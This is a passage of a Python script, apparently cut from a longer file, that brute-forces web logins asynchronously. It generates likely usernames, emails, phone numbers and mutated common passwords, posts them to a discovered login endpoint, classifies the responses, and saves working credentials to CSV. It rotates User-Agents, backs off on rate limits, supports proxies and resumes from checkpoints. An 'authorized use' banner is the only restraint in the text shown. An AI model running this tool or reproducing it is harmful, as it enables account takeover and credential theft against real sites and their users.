        mode, reason = "json", "endpoint path contains /api/"
    else:
        mode, reason = "form", "default (urlencoded form)"
    say(f"Submission mode: {mode} (reason: {reason})")

    return {
        "endpoint": endpoint,
        "mode": "json" if mode == "json" else "form",
        "user_field": user_field,
        "pass_field": pass_field,
        "login_page": page_url,
        "candidates": [u for u, _ in ranked],
    }


# ----------------------------------------------------------------------------
# SECTION 3: Lazy username & password generators (no full lists in RAM)
# ----------------------------------------------------------------------------

def _latin_bases(cfg) -> Iterator[str]:
    """Yield role and name-shaped identifier bases lazily."""
    for role in cfg.ROLES:
        yield role
    for first in cfg.FIRST_NAMES:
        yield first
        for last in cfg.LAST_NAMES:
            for sep in cfg.NAME_SEPARATORS:
                yield first + sep + last


def username_generator(cfg) -> Iterator[str]:
    """Priority-ordered, deduplicated, lazy username stream."""
    seen: set[str] = set()

    def emit(s: str) -> str | None:
        if s and s not in seen:
            seen.add(s)
            return s
        return None

    # 1) roles and role+suffix (most likely to hit admin-style accounts)
    for role in cfg.ROLES:
        for suffix in cfg.ROLE_SUFFIXES:
            v = emit(role + suffix)
            if v:
                yield v

    # 2) name patterns + digit suffixes
    for first in cfg.FIRST_NAMES:
        for last in cfg.LAST_NAMES:
            for sep in cfg.NAME_SEPARATORS:
                v = emit(first + sep + last)
                if v:
                    yield v
        for suffix in ("123", "1", "007"):
            v = emit(first + suffix)
            if v:
                yield v

    # 3) email patterns (target domain derived from BASE_URL is added)
    if cfg.EMAIL_ENABLE:
        parsed = urlsplit(cfg.BASE_URL)
        domain = (parsed.hostname or "").lower().removeprefix("www.")
        domains = list(dict.fromkeys([domain] + list(cfg.EMAIL_DOMAINS))) if domain else list(cfg.EMAIL_DOMAINS)
        for base in _latin_bases(cfg):
            for d in domains:
                v = emit(f"{base}@{d}")
                if v:
                    yield v

    # 4) phone-number patterns (opt-in; still generated one at a time)
    if cfg.PHONE_ENABLE:
        for cc in cfg.PHONE_COUNTRY_CODES:
            for pref in cfg.PHONE_LOCAL_PREFIXES:
                for num in range(cfg.PHONE_SUFFIX_START, cfg.PHONE_SUFFIX_END + 1):
                    v = emit(cc + pref + str(num))
                    if v:
                        yield v


def password_generator(cfg) -> Iterator[str]:
    """Top common passwords + systematic lazy mutations."""
    emitted = 0
    for base in cfg.COMMON_PASSWORDS:
        local: set[str] = set()

        def emit(p: str) -> str | None:
            nonlocal emitted
            if p and p not in local and emitted < cfg.MAX_MUTATIONS_PER_PASSWORD:
                local.add(p)
                emitted += 1
                return p
            return None

        cap = base[:1].upper() + base[1:]
        leet = base.translate(cfg.LEET_MAP)
        leet_cap = cap.translate(cfg.LEET_MAP)
        candidates = [
            base, cap, base.upper(),
            base + "!", cap + "!",
            base + "123", cap + "123",
            base + "123!", cap + "123!",
            leet, leet_cap,
            base + base, cap + cap,
        ]
        for year in cfg.YEARS:
            candidates.append(base + year)
            candidates.append(cap + year)
        for year in cfg.YEARS[:2]:
            candidates.append(cap + year + "!")
        for p in candidates:
            v = emit(p)
            if v:
                yield v


def iter_wordlist(path_str: str) -> Iterator[str]:
    """Stream a wordlist file line-by-line (blank lines and #comments skipped)."""
    with open(path_str, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                yield line


def combo_stream(cfg, users_file: str, passes_file: str) -> Iterator[tuple[str, str]]:
    """Cartesian product of users x passwords, fully lazy."""
    users = iter_wordlist(users_file) if users_file else username_generator(cfg)
    for username in users:
        passwords = iter_wordlist(passes_file) if passes_file else password_generator(cfg)
        for password in passwords:
            yield username, password


def count_lines(path_str: str) -> int:
    n = 0
    with open(path_str, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                n += 1
    return n


# ----------------------------------------------------------------------------
# SECTION 4: Three-tier response classification
# ----------------------------------------------------------------------------

def _json_verdict(obj: dict, cfg) -> tuple[str, str] | None:
    """Inspect JSON status/success/code/token fields. Failure wins conflicts."""
    flat = dict(obj)
    data = obj.get("data")
    if isinstance(data, dict):
        for k, v in data.items():
            flat.setdefault(k, v)
    low = {str(k).lower(): v for k, v in flat.items()}
    evidence = []

    def field(*names):
        for n in names:
            if n in low:
                return low[n]
        return None

    succ = field("success", "ok", "is_success", "isSuccess")
    status = field("status", "result", "state")
    code = field("code", "error_code", "errorCode", "errcode", "errno")
    msg = field("message", "msg", "error", "error_message", "detail", "description")
    ms = str(msg or "").lower()

    if succ is False or (isinstance(succ, str) and succ.lower() in ("false", "0")):
        return FAIL, f"json:success=false msg={one_line(ms, 80)}"
    if succ == 0 and isinstance(succ, int) and not isinstance(succ, bool):
        return FAIL, f"json:success=0 msg={one_line(ms, 80)}"
    if succ is True or (isinstance(succ, (str, int)) and str(succ).lower() in ("true", "1", "success", "ok")):
        evidence.append("json:success=true")
    if status is not None:
        st = str(status).lower()
        evidence.append(f"json:status={st}")
        if st in cfg.JSON_FAILURE_VALUES:
            return FAIL, "json:status=" + st + (f" msg={one_line(ms, 80)}" if ms else "")
        if st in cfg.JSON_SUCCESS_VALUES and not any(k in ms for k in cfg.JSON_FAILURE_KEYWORDS):
            evidence.append("json:status-success")
    if code is not None:
        evidence.append(f"json:code={code}")
        if code in cfg.JSON_FAILURE_CODES or str(code).upper() in cfg.JSON_FAILURE_CODES:
            return FAIL, f"json:code={code} msg={one_line(ms, 80)}"
        if code in (0, 200, "0", "200", "SUCCESS") and not any(k in ms for k in cfg.JSON_FAILURE_KEYWORDS):
            evidence.append("json:code-success")
    if ms and any(k in ms for k in cfg.JSON_FAILURE_KEYWORDS):
        return FAIL, f"json:msg={one_line(ms, 80)}"
    for tk in cfg.TOKEN_KEYS:
        val = low.get(tk)
        if isinstance(val, str) and len(val) > 8 and val.lower() not in ("null", "none", "false"):
            return SUCCESS, f"json:token_field={tk}"
    positive = any(e in evidence for e in ("json:status-success", "json:code-success", "json:success=true"))
    return (SUCCESS, " | ".join(evidence)) if positive else None


def classify_response(resp: Response, cfg, login_url: str, endpoint: str,
                      succ_markers, fail_markers) -> tuple[str, str]:
    bits = [f"http={resp.status}"]
    if resp.url.rstrip("/") != login_url.rstrip("/"):
        bits.append(f"final={one_line(resp.url, 90)}")
    body = resp.body or ""
    is_json = False

    # JSON API responses: evaluate structured status fields first.
    stripped = body.lstrip()
    if stripped.startswith("{") or stripped.startswith("["):
        try:
            obj = json.loads(body)
        except (ValueError, TypeError):
            obj = None
        if isinstance(obj, dict):
            is_json = True
            verdict = _json_verdict(obj, cfg)
            if verdict:
                return verdict[0], " | ".join(bits + [verdict[1]])
            bits.append("json:" + one_line(body, 110))

    s_hit = marker_hit(succ_markers, body)
    f_hit = marker_hit(fail_markers, body)
    if s_hit and not f_hit:
        return SUCCESS, " | ".join(bits + [f"success_marker={one_line(s_hit, 60)}"])
    if f_hit and not s_hit:
        return FAIL, " | ".join(bits + [f"fail_marker={one_line(f_hit, 60)}"])
    if s_hit and f_hit:
        return UNKNOWN, " | ".join(bits + [f"ambiguous markers: {s_hit} / {f_hit}"])

    if resp.status in (401, 403):
        return FAIL, " | ".join(bits + ["status=unauthorized"])
    if resp.status >= 400:
        return FAIL, " | ".join(bits + ["http_error"])
    # HTML form login that ended up on a different page with a 2xx status.
    # Ignore JSON APIs and redirects that merely land on the login endpoint.
    final = resp.url.rstrip("/")
    if (200 <= resp.status < 300 and not is_json
            and final not in (login_url.rstrip("/"), endpoint.rstrip("/"))):
        return SUCCESS, " | ".join(bits + ["redirected_away_from_login"])
    if 200 <= resp.status < 300 and not body.strip():
        return UNKNOWN, " | ".join(bits + ["empty_200_body"])
    return UNKNOWN, " | ".join(bits + [f"snippet={one_line(body)}"])


# ----------------------------------------------------------------------------
# SECTION 5: Checkpointing & CSV output
# ----------------------------------------------------------------------------

class Checkpoint:
    """
    Append-only newline-delimited JSON (NDJSON) checkpoint. Each tried pair is
    one short line, flushed and fsynced so Ctrl+C or phone sleep cannot corrupt
    it, and O(1) to append even at 100,000+ combinations. Only compact 12-byte
    digests are kept in RAM. Also reads legacy single-object JSON checkpoints.
    """

    def __init__(self, path: Path, resume: bool):
        self.path = path
        self.seen: set[bytes] = set()
        self.started = utc_now()
        self.count = 0
        self._fh = None
        if resume and path.exists():
            try:
                with open(path, "r", encoding="utf-8") as fh:
                    first = fh.readline().strip()
                    if first.startswith("{"):
                        obj = json.loads(first)
                        if obj.get("type") == "meta":
                            self.started = obj.get("started", self.started)
                            for line in fh:
                                line = line.strip()
                                if not line:
                                    continue
                                rec = json.loads(line)
                                self.seen.add(pair_digest(rec["u"], rec["p"]))
                                self.count += 1
                        elif "tried" in obj:  # legacy v1 whole-file JSON
                            self.started = obj.get("started", self.started)
                            for u, p in obj.get("tried", []):
                                self.seen.add(pair_digest(u, p))
                                self.count += 1
                        else:
                            self.seen.add(pair_digest(obj["u"], obj["p"]))
                            self.count += 1
                            for line in fh:
                                line = line.strip()
                                if not line:
                                    continue
                                rec = json.loads(line)
                                self.seen.add(pair_digest(rec["u"], rec["p"]))
                                self.count += 1
                print(f"[+] Resumed checkpoint: {self.count:,} previously tried pairs "
                      f"from {path}")
            except Exception as e:
                print(f"[!] Checkpoint unreadable ({e}); starting fresh.")
                self.seen.clear()
                self.count = 0

    def open(self, meta: dict):
        self._fh = open(self.path, "a", encoding="utf-8")
        self._fh.write(json.dumps(
            {"version": 2, "type": "meta", "started": self.started, "meta": meta},
            separators=(",", ":"), ensure_ascii=False,
        ) + "\n")
        self._fh.flush()
        os.fsync(self._fh.fileno())

    def save(self, pairs: list[list[str]], meta: dict):
        if self._fh is None:
            self.open(meta)
        for u, p in pairs:
            self._fh.write(json.dumps({"u": u, "p": p}, separators=(",", ":"),
                                      ensure_ascii=False) + "\n")
        self._fh.flush()
        os.fsync(self._fh.fileno())

    def close(self):
        if self._fh is not None:
            self._fh.close()
            self._fh = None


# ----------------------------------------------------------------------------
# SECTION 6: Async scanning engine
# ----------------------------------------------------------------------------

class Scanner:
    def __init__(self, cfg, discovery: dict, backend, combo_iter: Iterator,
                 paths: dict, checkpoint: Checkpoint, total_hint: int | None,
                 say):
        self.cfg = cfg
        self.d = discovery
        self.backend = backend
        self.combos = combo_iter
        self.paths = paths
        self.cp = checkpoint
        self.total_hint = total_hint
        self.say = say

        self.sem = asyncio.Semaphore(cfg.CONCURRENCY)
        self.pace_lock = asyncio.Lock()
        self.claim_lock = asyncio.Lock()
        self.claimed = 0
        self.next_slot = 0.0
        self.stop_event = asyncio.Event()
        self.stats = {
            "tries": 0, "success": 0, "fail": 0, "unknown": 0,
            "retries": 0, "errors": 0, "skipped": 0,
        }
        self.pending: list[list[str]] = []  # only un-flushed pairs, cleared on flush
        self.last_flush = time.monotonic()
        self.last_progress = time.monotonic()
        self.start_time = time.monotonic()
        self.req_counter = 0
        self.succ_markers = parse_markers(cfg.SUCCESS_MARKERS, cfg.MARKER_CASE_SENSITIVE)
        self.fail_markers = parse_markers(cfg.FAILURE_MARKERS, cfg.MARKER_CASE_SENSITIVE)
        self.csv_success = open(paths["found"], "a", newline="", encoding="utf-8")
        self.csv_review = open(paths["review"], "a", newline="", encoding="utf-8")
        self.w_success = csv.writer(self.csv_success)
        self.w_review = csv.writer(self.csv_review)

    async def pace(self):
        """Global pacer: at most 1 request start per DELAY seconds."""
        if self.cfg.DELAY <= 0:
            return
        loop = asyncio.get_running_loop()
        async with self.pace_lock:
            now = loop.time()
            wait = max(0.0, self.next_slot - now)
            self.next_slot = max(now, self.next_slot) + self.cfg.DELAY
        if wait > 0:
            await asyncio.sleep(wait)

    def next_headers(self) -> dict:
        self.req_counter += 1
        idx = (self.req_counter - 1) // max(1, self.cfg.ROTATE_EVERY)
        ua = self.cfg.USER_AGENTS[idx % len(self.cfg.USER_AGENTS)] if self.cfg.UA_ROTATE \
            else self.cfg.USER_AGENTS[0]
        h = {"User-Agent": ua}
        if self.d["mode"] == "json":
            h["Content-Type"] = "application/json"
            h["Accept"] = "application/json, text/plain, */*"
            h["X-Requested-With"] = "XMLHttpRequest"
        else:
            h["Content-Type"] = "application/x-www-form-urlencoded"
            h["Accept"] = "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8"
        if self.d["login_page"]:
            h["Referer"] = self.d["login_page"]
        p = urlsplit(self.d["endpoint"])
        h["Origin"] = f"{p.scheme}://{p.netloc}"
        return h

    def body_for(self, user: str, password: str) -> str:
        payload = {self.d["user_field"]: user, self.d["pass_field"]: password}
        return json.dumps(payload, separators=(",", ":")) if self.d["mode"] == "json" \
            else urlencode(payload)

    def record(self, verdict: str, user: str, password: str, evidence: str):
        ts = utc_now()
        uf, pf = self.d["user_field"], self.d["pass_field"]
        if verdict == SUCCESS:
            self.stats["success"] += 1
            self.w_success.writerow([ts, uf, user, pf, password, evidence])
            self.csv_success.flush()
            self.say(f"!!! SUCCESS {user}:{password}  [{evidence}]")
        elif verdict == UNKNOWN:
            self.stats["unknown"] += 1
            self.w_review.writerow([ts, uf, user, pf, password, "UNKNOWN", evidence])
            self.csv_review.flush()
        else:
            self.stats["fail"] += 1

    async def test_combo(self, user: str, password: str):
        headers = self.next_headers()
        body = self.body_for(user, password)
        resp = None
        for attempt in range(self.cfg.MAX_RETRIES + 1):
            try:
                resp = await self.backend.request(
                    "POST", self.d["endpoint"], body, headers, self.cfg.TIMEOUT,
                )
            except (RequestError, asyncio.TimeoutError, OSError) as e:
                self.stats["errors"] += 1
                if attempt < self.cfg.MAX_RETRIES:
                    self.stats["retries"] += 1
                    delay = min(self.cfg.BACKOFF_BASE * (2 ** attempt) + random.uniform(0, 0.7),
                                self.cfg.BACKOFF_MAX)
                    logging.warning("Retry %d/%d for %s after %s (%.1fs)",
                                    attempt + 1, self.cfg.MAX_RETRIES, user, e, delay)
                    await asyncio.sleep(delay)
                    continue
                self.record(UNKNOWN, user, password, f"network_error={one_line(str(e), 100)}")
                return

            if resp.status == 429:
                ra = parse_retry_after(resp.header("retry-after"))
                delay = ra if ra is not None else self.cfg.RATE_LIMIT_BACKOFF * (2 ** attempt)
                delay = min(delay + random.uniform(0, 2.0), self.cfg.BACKOFF_MAX * 2)
                if attempt < self.cfg.MAX_RETRIES:
                    self.stats["retries"] += 1
                    logging.warning("HTTP 429; backing off %.1fs (Retry-After=%s)", delay,
                                    resp.header("retry-after") or "none")
                    await asyncio.sleep(delay)
                    continue
                self.record(UNKNOWN, user, password, "http=429 rate_limited")
                return

            if 500 <= resp.status < 600 and attempt < self.cfg.MAX_RETRIES:
                self.stats["retries"] += 1
                delay = min(self.cfg.BACKOFF_BASE * (2 ** attempt) + random.uniform(0, 0.7),
                            self.cfg.BACKOFF_MAX)
                logging.warning("HTTP %d; retrying in %.1fs", resp.status, delay)
                await asyncio.sleep(delay)
                continue
            break

        verdict, evidence = classify_response(
            resp, self.cfg, self.d["login_page"], self.d["endpoint"],
            self.succ_markers, self.fail_markers,
        )
        self.record(verdict, user, password, evidence)

    def flush_checkpoint(self, force: bool = False):
        now = time.monotonic()
        if not force and len(self.pending) < self.cfg.CHECKPOINT_EVERY \
                and now - self.last_flush < self.cfg.CHECKPOINT_SECONDS:
            return
        self.last_flush = now
        meta = {"endpoint": self.d["endpoint"], "mode": self.d["mode"],
                "user_field": self.d["user_field"], "pass_field": self.d["pass_field"],
                "stats": dict(self.stats)}
        batch = self.pending
        self.pending = []
        try:
            self.cp.save(batch, meta)
        except Exception as e:
            logging.error("Checkpoint save failed: %s", e)
            self.pending = batch + self.pending

    async def worker(self):
        while not self.stop_event.is_set():
            if self.cfg.MAX_TRIES and self.stats["tries"] >= self.cfg.MAX_TRIES:
                return
            try:
                user, password = next(self.combos)
            except StopIteration:
                # Do NOT signal stop_event here: sibling workers may already
                # hold the final combo and must be allowed to finish it.
                return
            key = pair_digest(user, password)
            if key in self.cp.seen:
                self.stats["skipped"] += 1
                continue
            # Claim a slot atomically so --max-tries is exact under concurrency.
            async with self.claim_lock:
                if self.cfg.MAX_TRIES and self.claimed >= self.cfg.MAX_TRIES:
                    self.stop_event.set()
                    return
                self.claimed += 1
            await self.pace()
            async with self.sem:
                await self.test_combo(user, password)
                self.cp.seen.add(key)
                self.pending.append([user, password])
                self.stats["tries"] += 1
                self.flush_checkpoint()

    def progress_line(self) -> str:
        s = self.stats
        elapsed = max(0.001, time.monotonic() - self.start_time)
        rate = s["tries"] / elapsed
        total = self.total_hint or self.cfg.ESTIMATED_TOTAL_COMBOS
        remaining = max(0, total - s["tries"] - s["skipped"])
        eta = remaining / rate if rate > 0 else 0
        h, rem = divmod(int(eta), 3600)
        m, sec = divmod(rem, 60)
        return (f"tries={s['tries']:,} | success={s['success']} | fail={s['fail']} | "
                f"unknown={s['unknown']} | skipped={s['skipped']} | "
                f"rate={rate:.1f}/s | ETA={h:02d}:{m:02d}:{sec:02d}")

    async def reporter(self):
        tty = sys.stdout.isatty()
        while not self.stop_event.is_set():
            await asyncio.sleep(0.4)
            now = time.monotonic()
            if now - self.last_progress < 0.9:
                continue
            self.last_progress = now
            line = self.progress_line()
            if tty:
                sys.stdout.write("\r" + line.ljust(110))
                sys.stdout.flush()
            else:
                sys.stdout.write("[*] " + line + "\n")
                sys.stdout.flush()

    async def run(self):
        def handle_signal():
            self.say("Interrupt received; finishing in-flight requests...")
            self.stop_event.set()

        loop = asyncio.get_running_loop()
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                loop.add_signal_handler(sig, handle_signal)
            except (NotImplementedError, RuntimeError):
                pass
        reporter_task = asyncio.create_task(self.reporter())
        try:
            workers = [asyncio.create_task(self.worker()) for _ in range(self.cfg.CONCURRENCY)]
            await asyncio.gather(*workers)
        except KeyboardInterrupt:
            handle_signal()
        finally:
            self.stop_event.set()
            await reporter_task
            self.flush_checkpoint(force=True)
            if sys.stdout.isatty():
                sys.stdout.write("\n")
            self.print_summary()

    def print_summary(self):
        elapsed = max(0.001, time.monotonic() - self.start_time)
        s = self.stats
        print("\n" + "=" * 68)
        print("  SCAN SUMMARY")
        print("=" * 68)
        print(f"  Endpoint        : {self.d['endpoint']}")
        print(f"  Mode / fields   : {self.d['mode']} | {self.d['user_field']} / {self.d['pass_field']}")
        print(f"  Tries completed : {s['tries']:,}")
        print(f"  SUCCESS         : {s['success']}")
        print(f"  FAIL            : {s['fail']:,}")
        print(f"  UNKNOWN         : {s['unknown']:,}  -> {self.paths['review']}")
        print(f"  Skipped (resume): {s['skipped']:,}")
        print(f"  Retries / errors: {s['retries']:,} / {s['errors']:,}")
        print(f"  Elapsed / rate  : {elapsed:.1f}s | {s['tries'] / elapsed:.2f} tries/s")
        print(f"  Credentials     : {self.paths['found']}")
        print(f"  Checkpoint      : {self.paths['checkpoint']}")
        print("=" * 68)

    async def close(self):
        self.flush_checkpoint(force=True)
        self.cp.close()
        self.csv_success.close()
        self.csv_review.close()
        await self.backend.close()


# ----------------------------------------------------------------------------
# SECTION 7: CLI & orchestration
# ----------------------------------------------------------------------------

def build_arg_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="Authorized async login credential tester (Termux-friendly).",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    p.add_argument("--url", default=CONFIG.BASE_URL, help="Base URL / login page")
    p.add_argument("--endpoint", default=CONFIG.ENDPOINT, help="Override discovered login endpoint")
    p.add_argument("--mode", choices=("auto", "form", "json"), default=CONFIG.MODE,
                   help="Submission content-type mode")
    p.add_argument("--concurrency", type=int, default=CONFIG.CONCURRENCY)
    p.add_argument("--delay", type=float, default=CONFIG.DELAY)
    p.add_argument("--timeout", type=float, default=CONFIG.TIMEOUT)
    p.add_argument("--users-file", default="", help="External username wordlist (priority over generator)")
    p.add_argument("--passes-file", default="", help="External password wordlist (priority over generator)")
    p.add_argument("--proxy", default=CONFIG.PROXY, help="http:// or socks5:// proxy URL")
    p.add_argument("--resume", action="store_true", help="Skip pairs recorded in checkpoint")
    p.add_argument("--dry-run", action="store_true", help="Show detection + first 25 combos, send no logins")
    p.add_argument("--output", default=CONFIG.OUTPUT_DIR, help="Directory for CSV/log/checkpoint outputs")
    # Extra knobs for adapting to unusual targets without editing code
    p.add_argument("--login-page", default=CONFIG.LOGIN_PAGE, help="Explicit page to parse for discovery")
    p.add_argument("--user-field", default=CONFIG.USER_FIELD, help="Override discovered username field")
    p.add_argument("--pass-field", default=CONFIG.PASS_FIELD, help="Override discovered password field")
    p.add_argument("--max-tries", type=int, default=CONFIG.MAX_TRIES, help="Stop after N tries (0=unlimited)")
    p.add_argument("--checkpoint", default="", help="Explicit checkpoint JSON path")
    p.add_argument("--no-js", action="store_true", help="Disable linked JS bundle discovery")
    p.add_argument("--no-ua-rotate", action="store_true", help="Use a single User-Agent")
    p.add_argument("--insecure", action="store_true", help="Disable TLS certificate verification")
    p.add_argument("--backend", choices=("auto", "aiohttp", "stdlib"), default=CONFIG.BACKEND,
                   help="HTTP engine (stdlib requires zero installs)")
    p.add_argument("--success-marker", action="append", default=[], help="Extra SUCCESS marker (repeatable)")
    p.add_argument("--failure-marker", action="append", default=[], help="Extra FAIL marker (repeatable)")
    return p


def apply_args(args) -> dict:
    CONFIG.BASE_URL = args.url
    CONFIG.LOGIN_PAGE = args.login_page
    CONFIG.ENDPOINT = args.endpoint
    CONFIG.MODE = args.mode
    CONFIG.USER_FIELD = args.user_field
    CONFIG.PASS_FIELD = args.pass_field
    CONFIG.CONCURRENCY = max(1, args.concurrency)
    CONFIG.DELAY = max(0.0, args.delay)
    CONFIG.TIMEOUT = max(1.0, args.timeout)
    CONFIG.PROXY = args.proxy
    CONFIG.MAX_TRIES = max(0, args.max_tries)
    CONFIG.DISCOVER_JS = not args.no_js
    CONFIG.UA_ROTATE = not args.no_ua_rotate
    CONFIG.VERIFY_TLS = not args.insecure
    CONFIG.BACKEND = args.backend
    if args.success_marker:
        CONFIG.SUCCESS_MARKERS = tuple(CONFIG.SUCCESS_MARKERS) + tuple(args.success_marker)
    if args.failure_marker:
        CONFIG.FAILURE_MARKERS = tuple(CONFIG.FAILURE_MARKERS) + tuple(args.failure_marker)
    for label, path in (("--users-file", args.users_file), ("--passes-file", args.passes_file)):
        if path and not Path(path).is_file():
            raise SystemExit(f"[!] {label} not found: {path}")
    out = Path(args.output)
    out.mkdir(parents=True, exist_ok=True)
    CONFIG.OUTPUT_DIR = str(out)
    return {
        "found": str(out / CONFIG.FOUND_FILE),
        "review": str(out / CONFIG.REVIEW_FILE),
        "log": str(out / CONFIG.LOG_FILE),
        "checkpoint": args.checkpoint or str(out / CONFIG.CHECKPOINT_FILE),
    }


def setup_logging(log_path: str):
    root = logging.getLogger()
    root.setLevel(logging.INFO)
    for h in list(root.handlers):
        root.removeHandler(h)
    fh = RotatingFileHandler(log_path, maxBytes=CONFIG.LOG_MAX_BYTES,
                             backupCount=CONFIG.LOG_BACKUPS, encoding="utf-8")
    fh.setFormatter(logging.Formatter("%(asctime)s [%(levelname)s] %(message)s"))
    root.addHandler(fh)


def say(msg: str):
    """Print to console and mirror to scanner.log."""
    print("[*] " + msg)
    logging.info("%s", msg)


def total_estimate(cfg, users_file: str, passes_file: str) -> int | None:
    if users_file and passes_file:
        return count_lines(users_file) * count_lines(passes_file)
    return None


async def run_scan(cfg, discovery: dict, paths: dict, args):
    backend, name = make_backend(cfg, cfg.PROXY, cfg.BASE_URL)
    say(f"HTTP backend: {name}")
    users = args.users_file or None
    passes = args.passes_file or None
    combo_iter = combo_stream(cfg, users, passes)
    cp = Checkpoint(Path(paths["checkpoint"]), args.resume)
    total = total_estimate(cfg, users, passes)
    scanner = Scanner(cfg, discovery, backend, combo_iter, paths, cp, total, say)
    try:
        logging.info("Scan started | endpoint=%s mode=%s fields=%s/%s",
                     discovery["endpoint"], discovery["mode"],
                     discovery["user_field"], discovery["pass_field"])
        await scanner.run()
        logging.info("Scan finished | stats=%s", scanner.stats)
    finally:
        await scanner.close()


def main():
    args = build_arg_parser().parse_args()
    paths = apply_args(args)
    setup_logging(paths["log"])
    say("Authorized security assessment tool — ensure you have written permission.")
    say(f"Target: {CONFIG.BASE_URL} | concurrency={CONFIG.CONCURRENCY} "
        f"delay={CONFIG.DELAY}s timeout={CONFIG.TIMEOUT}s")

    try:
        discovery = asyncio.run(discover(CONFIG, say))
        if args.dry_run:
            print("\n" + "=" * 68)
            print("  DRY RUN — no credential requests will be sent")
            print("=" * 68)
            print(f"  Endpoint : {discovery['endpoint']}")
            print(f"  Mode     : {discovery['mode']}")
            print(f"  Fields   : {discovery['user_field']} / {discovery['pass_field']}")
            print(f"  Users    : {args.users_file or 'built-in lazy generators'}")
            print(f"  Passes   : {args.passes_file or 'built-in lazy generators'}")
            print("  First 25 combinations:")
            it = combo_stream(CONFIG, args.users_file or None, args.passes_file or None)
            for i, (u, p) in enumerate(itertools.islice(it, 25), 1):
                print(f"    {i:2d}. {u:<32} {p}")
            print("=" * 68)
            return 0
        asyncio.run(run_scan(CONFIG, discovery, paths, args))
    except KeyboardInterrupt:
        print("\n[!] Interrupted. Checkpoint saved. Exiting cleanly.")
        return 130
    return 0


if __name__ == "__main__":
    sys.exit(main())
